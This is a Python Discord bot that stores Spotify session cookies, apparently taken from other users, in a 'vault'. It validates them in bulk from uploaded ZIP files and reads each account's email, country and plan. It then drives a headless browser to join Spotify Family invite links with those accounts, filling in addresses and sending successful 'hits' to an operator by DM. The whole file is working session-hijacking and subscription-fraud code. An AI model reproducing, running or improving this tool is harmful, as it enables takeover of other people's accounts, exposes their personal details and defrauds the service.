import os, re, json, time, sqlite3, asyncio, logging, zipfile, io
from pathlib import Path
import httpx
import discord
from discord import app_commands
from discord.ext import commands
from playwright.async_api import async_playwright

# ---------------------------------------------------------------------------
# CONFIG
# ---------------------------------------------------------------------------
TOKEN = os.getenv("DISCORD_TOKEN", "")
HIT_USER_ID = int(os.getenv("HIT_USER_ID", "0") or "0")
PROXY = os.getenv("SPOTIFY_PROXY", "")  # opcional: http://user:pass@ip:port
CONCURRENCY = int(os.getenv("SPOTIFY_CONCURRENCY", "2"))
SPOTIFY_DOMAIN = ".spotify.com"
DB = Path("/app/data/vault.db")

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36")

logging.basicConfig(level=logging.INFO, format="%(asctime)s [%(levelname)s] %(message)s")
log = logging.getLogger("sp-bot")

# ---------------------------------------------------------------------------
# VAULT (SQLite)
# ---------------------------------------------------------------------------
def db():
    DB.parent.mkdir(parents=True, exist_ok=True)
    c = sqlite3.connect(DB)
    c.row_factory = sqlite3.Row
    return c

def init_db():
    with db() as c:
        c.execute("""CREATE TABLE IF NOT EXISTS cookies(
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            name TEXT, cookies_json TEXT, account_email TEXT,
            account_country TEXT, account_product TEXT,
            status TEXT DEFAULT 'unused', joined_url TEXT,
            joined_at REAL, created_at REAL)""")
        c.execute("""CREATE TABLE IF NOT EXISTS hits(
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            cookie_id INTEGER, link TEXT, status TEXT, plan TEXT,
            account TEXT, detail TEXT, ts REAL)""")
        # migración simple por si faltan columnas en DB vieja
        cols = [r[1] for r in c.execute("PRAGMA table_info(cookies)").fetchall()]
        for name, typ in [("account_country", "TEXT"), ("account_product", "TEXT")]:
            if name not in cols:
                c.execute(f"ALTER TABLE cookies ADD COLUMN {name} {typ}")
        c.commit()

def add_cookie(name, cookies, email=None, country=None, product=None):
    with db() as c:
        cur = c.execute(
            "INSERT INTO cookies(name,cookies_json,account_email,account_country,account_product,created_at) "
            "VALUES(?,?,?,?,?,?)",
            (name, json.dumps(cookies), email, country, product, time.time()))
        cid = cur.lastrowid; c.commit()
    return cid

def list_cookies():
    with db() as c:
        rows = c.execute("""SELECT id,name,account_email,account_country,account_product,
                            status,joined_url,joined_at FROM cookies ORDER BY id""").fetchall()
    return [dict(r) for r in rows]

def get_cookie(cid):
    with db() as c:
        row = c.execute("SELECT * FROM cookies WHERE id=?", (cid,)).fetchone()
    return dict(row) if row else None

def available_cookies():
    with db() as c:
        rows = c.execute("SELECT id,name,cookies_json FROM cookies WHERE status='unused' ORDER BY id").fetchall()
    return [{"id": r["id"], "name": r["name"], "cookies": json.loads(r["cookies_json"])} for r in rows]

def update_account_info(cid, email=None, country=None, product=None):
    with db() as c:
        c.execute("""UPDATE cookies SET
                     account_email=COALESCE(?,account_email),
                     account_country=COALESCE(?,account_country),
                     account_product=COALESCE(?,account_product)
                     WHERE id=?""", (email, country, product, cid))
        c.commit()

def mark_joined(cid, url, email=None, country=None, product=None):
    with db() as c:
        c.execute("""UPDATE cookies SET status='joined',joined_url=?,joined_at=?,
                     account_email=COALESCE(?,account_email),
                     account_country=COALESCE(?,account_country),
                     account_product=COALESCE(?,account_product)
                     WHERE id=?""", (url, time.time(), email, country, product, cid))
        c.commit()

def mark_invalid(cid):
    with db() as c:
        c.execute("UPDATE cookies SET status='invalid' WHERE id=?", (cid,)); c.commit()

def delete_cookie(cid):
    with db() as c:
        c.execute("DELETE FROM cookies WHERE id=?", (cid,)); c.commit()

def clean_invalid():
    with db() as c:
        n = c.execute("DELETE FROM cookies WHERE status='invalid'").rowcount
        c.commit()
    return n

def save_hit(cid, link, status, plan, account, detail):
    with db() as c:
        c.execute("INSERT INTO hits(cookie_id,link,status,plan,account,detail,ts) VALUES(?,?,?,?,?,?,?)",
                  (cid, link, status, plan, account, detail, time.time())); c.commit()

# ---------------------------------------------------------------------------
# COOKIE PARSER
# ---------------------------------------------------------------------------
def parse_cookies(text: str) -> dict:
    text = (text or "").strip()
    if not text:
        return {}
    if text.startswith("[") or text.startswith("{"):
        try:
            data = json.loads(text)
            if isinstance(data, list):
                return {c["name"]: c["value"] for c in data if "name" in c and "value" in c}
            if isinstance(data, dict):
                return {k: str(v) for k, v in data.items()}
        except Exception:
            pass
    if "\t" in text:
        out = {}
        for line in text.splitlines():
            if not line.strip() or line.startswith("#"):
                continue
            p = line.split("\t")
            if len(p) >= 7:
                out[p[5]] = p[6]
        if out:
            return out
    out = {}
    for pair in re.split(r"[;\n]", text):
        if "=" in pair:
            k, v = pair.strip().split("=", 1)
            if k and v:
                out[k.strip()] = v.strip()
    return out

# ---------------------------------------------------------------------------
# FAST VALIDATION — token + /v1/me  (no browser)
# ---------------------------------------------------------------------------
TOKEN_URL = "https://open.spotify.com/get_access_token?reason=transport&productType=web_player"

async def get_access_token(cookies: dict):
    """sp_dc → accessToken (webplayer). Devuelve dict o None."""
    sp_dc = cookies.get("sp_dc")
    if not sp_dc:
        return None
    h = {"User-Agent": UA, "Cookie": f"sp_dc={sp_dc}"}
    try:
        async with httpx.AsyncClient(timeout=20, proxy=PROXY or None) as c:
            r = await c.get(TOKEN_URL, headers=h)
            if r.status_code != 200:
                return None
            data = r.json()
            if data.get("isAnonymous"):
                return None
            return data
    except Exception as e:
        log.warning(f"get_access_token error: {e}")
        return None

async def get_me(access_token: str):
    """Bearer → perfil: email, country, product (premium/free), display_name, id."""
    h = {"Authorization": f"Bearer {access_token}"}
    try:
        async with httpx.AsyncClient(timeout=20, proxy=PROXY or None) as c:
            r = await c.get("https://api.spotify.com/v1/me", headers=h)
            if r.status_code != 200:
                return None
            return r.json()
    except Exception as e:
        log.warning(f"get_me error: {e}")
        return None

async def fast_validate(cookies: dict):
    """Devuelve (ok, info) sin abrir navegador."""
    tok = await get_access_token(cookies)
    if not tok:
        return False, None
    me = await get_me(tok.get("accessToken", ""))
    info = {
        "email": (me or {}).get("email"),
        "country": (me or {}).get("country"),
        "product": (me or {}).get("product"),
        "display_name": (me or {}).get("display_name"),
        "id": (me or {}).get("id"),
        "token_exp_ms": tok.get("accessTokenExpirationTimestampMs"),
    }
    return True, info

# ---------------------------------------------------------------------------
# PLAYWRIGHT CHECKER (join Family)
# ---------------------------------------------------------------------------
FULL_PATTERNS = [
    "family plan you tried to join is full",
    "plan familiar al que intentas unirte está completo",
    "plan is full", "familia está llena", "no more spots",
    "capacity", "lleno", "completo",
]
EXPIRED_PATTERNS = [
    "invalid link", "link expired", "no longer valid",
    "enlace no es válido", "invitación ha expirado", "caducado",
    "out of tune", "expired",
]
JOINED_PATTERNS = [
    "welcome to family", "you're in", "you are in", "joined",
    "bienvenido", "disfruta", "success", "you've joined",
]
NEEDS_ADDRESS_PATTERNS = [
    "confirm your address", "confirma tu dirección", "enter your address",
    "ingresa tu dirección", "address",
]
ALREADY_PATTERNS = [
    "already a member", "already in this plan", "ya eres miembro",
    "already part of a family", "ya perteneces",
]
CANT_JOIN_PATTERNS = [
    "you can't join this plan", "no puedes unirte a este plan",
    "can't join", "cannot join",
]
TWELVE_MONTH_PATTERNS = [
    "12 months", "12 meses", "can't join a different family",
    "can't join a different family or duo",
]
COUNTRY_PATTERNS = [
    "country", "país", "region", "región", "different country",
]
QR_PATTERNS = [
    "scan the qr", "escanear el código", "qr code", "verification required",
    "verificación requerida",
]

async def _body(page) -> str:
    try:
        return (await page.locator("body").inner_text()).lower()
    except Exception:
        return ""

async def check_link(browser, cookies: dict, url: str, address: str | None = None):
    """
    Returns dict: status, detail, plan, account, country, product, final_url
    status: joined | full | expired | invalid_cookie | already_member |
            cant_join | twelve_month | country_mismatch | qr_required |
            needs_address | unknown | error
    """
    out = {"status": "unknown", "detail": "", "plan": None,
           "account": None, "country": None, "product": None, "final_url": None}

    # 1. fast pre-check (si la cookie está muerta, no abrimos browser)
    ok, info = await fast_validate(cookies)
    if not ok:
        out["status"] = "invalid_cookie"
        out["detail"] = "sp_dc invalid/expired (get_access_token failed)"
        return out
    out["account"] = info.get("email")
    out["country"] = info.get("country")
    out["product"] = info.get("product")

    ctx = await browser.new_context(user_agent=UA, locale="en-US")
    join_responses = []
    try:
        await ctx.add_cookies([
            {"name": n, "value": v, "domain": SPOTIFY_DOMAIN, "path": "/", "secure": True}
            for n, v in cookies.items()
        ])
        page = await ctx.new_page()

        async def on_response(resp):
            if "/family/" in resp.url and resp.request.method in ("POST", "PUT"):
                join_responses.append(resp)
        page.on("response", on_response)

        await page.goto(url, wait_until="domcontentloaded", timeout=45000)
        await page.wait_for_timeout(3000)
        out["final_url"] = page.url

        if "/login" in page.url or "/signup" in page.url:
            out["status"] = "invalid_cookie"
            out["detail"] = "Redirected to login"
            return out

        body = await _body(page)

        # Detectar errores tempranos en la landing
        if any(p in body for p in FULL_PATTERNS):
            out["status"] = "full"; out["detail"] = "Plan full (landing)"; return out
        if any(p in body for p in EXPIRED_PATTERNS):
            out["status"] = "expired"; out["detail"] = "Link expired/invalid (landing)"; return out
        if any(p in body for p in ALREADY_PATTERNS):
            out["status"] = "already_member"; out["plan"] = "Family"; out["detail"] = "Already in a plan"; return out
        if any(p in body for p in TWELVE_MONTH_PATTERNS):
            out["status"] = "twelve_month"; out["detail"] = "12-month Family/Duo restriction"; return out
        if any(p in body for p in CANT_JOIN_PATTERNS):
            out["status"] = "cant_join"; out["detail"] = "You can't join this plan"; return out
        if any(p in body for p in QR_PATTERNS):
            out["status"] = "qr_required"; out["detail"] = "QR verification required"; return out

        # Buscar botón Accept
        accept = None
        for sel in [
            "button:has-text('Accept invite')", "button:has-text('Aceptar invitación')",
            "a:has-text('Accept invite')", "a:has-text('Aceptar invitación')",
            "button:has-text('Accept')", "button:has-text('Aceptar')",
            "button:has-text('Continue')", "button:has-text('Continuar')",
        ]:
            loc = page.locator(sel).first
            if await loc.count() > 0:
                accept = loc; break

        if accept is None:
            if any(p in body for p in NEEDS_ADDRESS_PATTERNS):
                out["status"] = "needs_address"; out["detail"] = "Address step (no accept button)"; return out
            out["detail"] = "No accept button found"
            return out

        await accept.click(timeout=10000)
        await page.wait_for_timeout(5000)
        out["final_url"] = page.url
        body = await _body(page)

        # Confirmación de cuenta
        yes_btn = page.locator("button:has-text('Yes, continue'), button:has-text('Sí, continuar'), button:has-text('Yes')").first
        if await yes_btn.count() > 0:
            try:
                await yes_btn.click(timeout=5000)
                await page.wait_for_timeout(3000)
            except Exception:
                pass

        # Paso de dirección
        addr_input = page.locator(
            "input[name='address'], input[placeholder*='address' i], input[placeholder*='dirección' i], "
            "input[placeholder*='street' i], input[placeholder*='calle' i]"
        ).first
        if await addr_input.count() > 0 and address:
            await addr_input.fill(address)
            submit = page.locator("button[type='submit'], button:has-text('Confirm'), button:has-text('Confirmar'), button:has-text('Submit')").first
            if await submit.count() > 0:
                await submit.click()
                await page.wait_for_timeout(5000)
                body = await _body(page)

        # Re-evaluar
        if any(p in body for p in JOINED_PATTERNS):
            out["status"] = "joined"; out["plan"] = "Family"; out["detail"] = "Joined Family plan"
        elif any(p in body for p in FULL_PATTERNS):
            out["status"] = "full"; out["detail"] = "Plan full"
        elif any(p in body for p in EXPIRED_PATTERNS):
            out["status"] = "expired"; out["detail"] = "Link expired"
        elif any(p in body for p in TWELVE_MONTH_PATTERNS):
            out["status"] = "twelve_month"; out["detail"] = "12-month restriction"
        elif any(p in body for p in CANT_JOIN_PATTERNS):
            out["status"] = "cant_join"; out["detail"] = "Can't join this plan"
        elif any(p in body for p in QR_PATTERNS):
            out["status"] = "qr_required"; out["detail"] = "QR verification required"
        elif any(p in body for p in COUNTRY_PATTERNS) and "address" not in body:
            out["status"] = "country_mismatch"; out["detail"] = "Country/region mismatch"
        elif any(p in body for p in NEEDS_ADDRESS_PATTERNS) and not address:
            out["status"] = "needs_address"; out["detail"] = "Address confirmation required"
        elif any(p in body for p in ALREADY_PATTERNS):
            out["status"] = "already_member"; out["plan"] = "Family"; out["detail"] = "Already member"
        else:
            # Fallback: inspeccionar respuestas de red
            for resp in join_responses:
                try:
                    st = resp.status
                    txt = (await resp.text()).lower()
                    if st in (200, 201, 204) and "full" not in txt:
                        out["status"] = "joined"; out["plan"] = "Family"
                        out["detail"] = f"Join API OK (HTTP {st})"; break
                    if "full" in txt or st in (409, 403):
                        out["status"] = "full"; out["detail"] = f"Join API failed (HTTP {st})"; break
                    if "12 months" in txt or "twelve" in txt:
                        out["status"] = "twelve_month"; out["detail"] = "12-month restriction"; break
                except Exception:
                    pass
            if out["status"] == "unknown":
                out["detail"] = "Unrecognized result"
        return out
    except Exception as e:
        out["status"] = "error"; out["detail"] = str(e); return out
    finally:
        try: await ctx.close()
        except Exception: pass

# ---------------------------------------------------------------------------
# DISCORD
# ---------------------------------------------------------------------------
intents = discord.Intents.default()
bot = commands.Bot(command_prefix="!", intents=intents)
tree = bot.tree

_pw = None
_browser = None
_lock = asyncio.Lock()
_sem = asyncio.Semaphore(CONCURRENCY)

async def get_browser():
    global _pw, _browser
    async with _lock:
        if _browser: return _browser
        _pw = await async_playwright().start()
        _browser = await _pw.chromium.launch(
            headless=True,
            args=["--no-sandbox", "--disable-dev-shm-usage", "--disable-gpu"])
        return _browser

STATUS_EMOJI = {
    "joined": "🎉", "full": "❌", "expired": "⏰", "invalid_cookie": "🚫",
    "needs_address": "⚠️", "already_member": "ℹ️", "cant_join": "🚫",
    "twelve_month": "⛔", "country_mismatch": "🌍", "qr_required": "📱",
    "unknown": "❓", "error": "💥",
}
STATUS_COLOR = {
    "joined": 0x1DB954, "full": 0xF87171, "expired": 0xFBBF24,
    "invalid_cookie": 0x9CA3AF, "needs_address": 0xF97316,
    "already_member": 0x60A5FA, "cant_join": 0xEF4444,
    "twelve_month": 0xB91C1C, "country_mismatch": 0xA855F7,
    "qr_required": 0x8B5CF6, "unknown": 0x6B7280, "error": 0xDC2626,
}

def build_embed(cid, name, link, r):
    st = r["status"]
    emoji = STATUS_EMOJI.get(st, "❓")
    embed = discord.Embed(
        title=f"{emoji} Spotify Family — {st.upper()}",
        description=r.get("detail", ""),
        color=STATUS_COLOR.get(st, 0x6B7280),
        timestamp=discord.utils.utcnow())
    embed.add_field(name="Plan", value=r.get("plan") or "Family", inline=True)
    embed.add_field(name="Cookie", value=f"#{cid} `{name}`", inline=True)
    if r.get("account"): embed.add_field(name="Account", value=r["account"], inline=True)
    if r.get("country"): embed.add_field(name="Country", value=r["country"], inline=True)
    if r.get("product"): embed.add_field(name="Product", value=r["product"], inline=True)
    embed.add_field(name="Invite", value=f"```{link[:180]}```", inline=False)
    return embed

async def notify_hit(cid, name, link, r, source_user=None):
    embed = build_embed(cid, name, link, r)
    targets = []
    if HIT_USER_ID:
        try: targets.append(await bot.fetch_user(HIT_USER_ID))
        except Exception as e: log.warning(f"no HIT_USER_ID user: {e}")
    elif source_user:
        targets.append(source_user)
    else:
        try:
            app = await bot.application_info()
            targets.append(app.owner)
        except Exception: pass
    for t in targets:
        try: await t.send(embed=embed)
        except Exception as e: log.warning(f"DM failed to {t}: {e}")

# ---------------------------------------------------------------------------
# MODAL
# ---------------------------------------------------------------------------
class AddCookieModal(discord.ui.Modal, title="Add Spotify Cookie"):
    name_input = discord.ui.TextInput(label="Name", placeholder="acc1", max_length=64)
    cookie_input = discord.ui.TextInput(
        label="Cookie (Netscape / JSON / sp_dc=...; sp_key=...)",
        style=discord.TextStyle.paragraph, max_length=4000)

    async def on_submit(self, interaction):
        cookies = parse_cookies(self.cookie_input.value)
        if not cookies:
            await interaction.response.send_message("❌ Could not parse cookies", ephemeral=True); return
        ok, info = await fast_validate(cookies)
        if not ok:
            await interaction.response.send_message("❌ Cookie invalid (sp_dc failed token check)", ephemeral=True); return
        cid = add_cookie(self.name_input.value.strip(), cookies,
                         email=info.get("email"), country=info.get("country"),
                         product=info.get("product"))
        await interaction.response.send_message(
            f"✅ Cookie `#{cid}` `{self.name_input.value}` added\n"
            f"📧 `{info.get('email')}` · 🌍 `{info.get('country')}` · 🎫 `{info.get('product')}`",
            ephemeral=True)

# ---------------------------------------------------------------------------
# COMMANDS
# ---------------------------------------------------------------------------
@tree.command(name="addcookie", description="Add Spotify session cookie")
async def addcookie(interaction: discord.Interaction):
    await interaction.response.send_modal(AddCookieModal())

@tree.command(name="vault", description="List cookies")
async def vault_cmd(interaction: discord.Interaction):
    items = list_cookies()
    if not items:
        await interaction.response.send_message("Vault empty. Use `/addcookie`.", ephemeral=True); return
    lines = []
    for c in items:
        emoji = {"unused": "🟢", "joined": "🎉", "invalid": "❌"}.get(c["status"], "⚪")
        line = f"{emoji} `#{c['id']}` **{c['name']}** — {c['status']}"
        if c.get("account_email"): line += f" · `{c['account_email']}`"
        if c.get("account_country"): line += f" · 🌍 `{c['account_country']}`"
        if c.get("account_product"): line += f" · 🎫 `{c['account_product']}`"
        lines.append(line)
    await interaction.response.send_message(
        embed=discord.Embed(title=f"Cookie Vault ({len(items)})", description="\n".join(lines), color=0x1DB954),
        ephemeral=True)

@tree.command(name="removecookie", description="Remove a cookie")
async def removecookie(interaction: discord.Interaction, id: int):
    delete_cookie(id)
    await interaction.response.send_message(f"🗑️ Cookie #{id} removed.", ephemeral=True)

@tree.command(name="cleaninvalid", description="Delete all invalid cookies")
async def cleaninvalid(interaction: discord.Interaction):
    n = clean_invalid()
    await interaction.response.send_message(f"🧹 Removed {n} invalid cookies.", ephemeral=True)

@tree.command(name="checktoken", description="Fast validate a cookie (no browser)")
async def checktoken(interaction: discord.Interaction, id: int):
    await interaction.response.defer(thinking=True)
    c = get_cookie(id)
    if not c:
        await interaction.followup.send(f"❌ Cookie #{id} not found."); return
    cookies = json.loads(c["cookies_json"])
    ok, info = await fast_validate(cookies)
    if not ok:
        mark_invalid(id)
        await interaction.followup.send(f"🚫 Cookie #{id} `{c['name']}` is INVALID (token check failed)."); return
    update_account_info(id, email=info.get("email"), country=info.get("country"), product=info.get("product"))
    embed = discord.Embed(title=f"✅ Cookie #{id} — ALIVE", color=0x1DB954)
    embed.add_field(name="Email", value=info.get("email") or "N/A", inline=True)
    embed.add_field(name="Country", value=info.get("country") or "N/A", inline=True)
    embed.add_field(name="Product", value=info.get("product") or "N/A", inline=True)
    if info.get("display_name"): embed.add_field(name="Name", value=info["display_name"], inline=True)
    if info.get("id"): embed.add_field(name="User ID", value=info["id"], inline=True)
    if info.get("token_exp_ms"):
        embed.add_field(name="Token exp", value=f"<t:{int(info['token_exp_ms']/1000)}:R>", inline=True)
    await interaction.followup.send(embed=embed)

@tree.command(name="info", description="Show account info from a cookie")
async def info_cmd(interaction: discord.Interaction, id: int):
    await interaction.response.defer(thinking=True)
    c = get_cookie(id)
    if not c:
        await interaction.followup.send(f"❌ Cookie #{id} not found."); return
    cookies = json.loads(c["cookies_json"])
    ok, info = await fast_validate(cookies)
    if not ok:
        mark_invalid(id)
        await interaction.followup.send(f"🚫 Cookie #{id} invalid."); return
    update_account_info(id, email=info.get("email"), country=info.get("country"), product=info.get("product"))
    embed = discord.Embed(title=f"👤 Account info — `{c['name']}`", color=0x1DB954)
    embed.add_field(name="Email", value=info.get("email") or "N/A", inline=True)
    embed.add_field(name="Country", value=info.get("country") or "N/A", inline=True)
    embed.add_field(name="Product", value=info.get("product") or "N/A", inline=True)
    embed.add_field(name="Display name", value=info.get("display_name") or "N/A", inline=True)
    embed.add_field(name="User ID", value=info.get("id") or "N/A", inline=True)
    embed.add_field(name="Status", value=c.get("status") or "?", inline=True)
    if c.get("joined_url"): embed.add_field(name="Joined URL", value=f"```{c['joined_url'][:180]}```", inline=False)
    await interaction.followup.send(embed=embed)

@tree.command(name="checklink", description="Check one invite link (uses first available cookie)")
async def checklink(interaction: discord.Interaction, url: str, address: str = ""):
    await interaction.response.defer(thinking=True)
    cookies = available_cookies()
    if not cookies:
        await interaction.followup.send("❌ No available cookies. Use `/addcookie`."); return
    browser = await get_browser()
    for c in cookies:
        async with _sem:
            r = await check_link(browser, c["cookies"], url, address=address or None)
        if r["status"] == "joined":
            mark_joined(c["id"], url, r.get("account"), r.get("country"), r.get("product"))
            save_hit(c["id"], url, "joined", r.get("plan"), r.get("account"), r.get("detail", ""))
            await notify_hit(c["id"], c["name"], url, r, source_user=interaction.user)
            await interaction.followup.send(f"🎉 Joined with `{c['name']}`. Hit sent to DM.")
            return
        if r["status"] in ("full", "expired", "already_member", "cant_join", "twelve_month", "qr_required", "country_mismatch"):
            await interaction.followup.send(embed=build_embed(c["id"], c["name"], url, r))
            return
        if r["status"] == "invalid_cookie":
            mark_invalid(c["id"])
            continue
    await interaction.followup.send("No cookie could join (all invalid or failed).")

@tree.command(name="checklinks", description="Check links from a txt file (Link:/Address: format)")
async def checklinks(interaction: discord.Interaction, file: discord.Attachment):
    await interaction.response.defer(thinking=True)
    cookies = available_cookies()
    if not cookies:
        await interaction.followup.send("❌ No available cookies. Use `/addcookie`."); return

    raw = (await file.read()).decode("utf-8", errors="ignore")
    entries, link, addr, country = [], None, None, None
    for line in raw.splitlines():
        line = line.strip()
        if not line: continue
        m = re.search(r"https://www\.spotify\.com/family/join/invite/[A-Za-z0-9]+/?", line)
        if m:
            if link: entries.append((link, addr, country))
            link, addr, country = m.group(0), None, None
        elif "Address:" in line:
            addr = line.split("Address:", 1)[1].strip()
        elif "Country:" in line or "Region:" in line:
            country = line.split(":", 1)[1].strip()
    if link: entries.append((link, addr, country))
    if not entries:
        await interaction.followup.send("❌ No Spotify Family links found in file."); return

    browser = await get_browser()
    available = list(cookies)
    joined, summary = 0, []

    for idx, (url, add, ctry) in enumerate(entries, 1):
        if not available:
            summary.append(f"⚠️ Ran out of cookies at #{idx}"); break
        for c in list(available):
            async with _sem:
                r = await check_link(browser, c["cookies"], url, address=add)
            st = r["status"]
            if st == "joined":
                mark_joined(c["id"], url, r.get("account"), r.get("country"), r.get("product"))
                save_hit(c["id"], url, "joined", r.get("plan"), r.get("account"), r.get("detail", ""))
                await notify_hit(c["id"], c["name"], url, r, source_user=interaction.user)
                available.remove(c); joined += 1
                summary.append(f"🎉 #{idx} joined by `{c['name']}`")
                break
            elif st in ("full", "expired", "already_member", "cant_join", "twelve_month", "qr_required", "country_mismatch"):
                summary.append(f"{STATUS_EMOJI[st]} #{idx} {st}")
                break
            elif st == "invalid_cookie":
                mark_invalid(c["id"]); available.remove(c); continue
            else:
                continue

    embed = discord.Embed(
        title=f"🎵 Check complete — {joined}/{len(entries)} joined",
        description="\n".join(summary[:25]) + ("\n... truncated" if len(summary) > 25 else ""),
        color=0x1DB954 if joined else 0x6B7280)
    await interaction.followup.send(embed=embed)

@tree.command(name="batch", description="Upload ZIP with .txt cookies and validate all fast")
async def batch(interaction: discord.Interaction, file: discord.Attachment):
    await interaction.response.defer(thinking=True)
    raw = await file.read()
    try:
        z = zipfile.ZipFile(io.BytesIO(raw))
    except Exception as e:
        await interaction.followup.send(f"❌ Invalid ZIP: {e}"); return

    valid, invalid, lines = 0, 0, []
    for info in z.infolist():
        if ".." in info.filename or info.filename.startswith("/"):
            continue
        if not info.filename.lower().endswith((".txt", ".json")):
            continue
        try:
            txt = z.read(info).decode("utf-8", errors="ignore")
        except Exception:
            continue
        cookies = parse_cookies(txt)
        if not cookies:
            continue
        ok, inf = await fast_validate(cookies)
        if ok:
            cid = add_cookie(Path(info.filename).stem[:60], cookies,
                             email=inf.get("email"), country=inf.get("country"), product=inf.get("product"))
            valid += 1
            lines.append(f"✅ `#{cid}` {inf.get('email')} · {inf.get('country')} · {inf.get('product')}")
        else:
            invalid += 1
            lines.append(f"❌ {info.filename} (invalid)")

    embed = discord.Embed(
        title=f"📦 Batch — {valid} valid / {invalid} invalid",
        description="\n".join(lines[:25]) + ("\n... truncated" if len(lines) > 25 else ""),
        color=0x1DB954 if valid else 0xF87171)
    await interaction.followup.send(embed=embed)

@bot.event
async def on_ready():
    init_db()
    await tree.sync()
    log.info(f"✅ Bot ready as {bot.user}")

if __name__ == "__main__":
    bot.run(TOKEN)
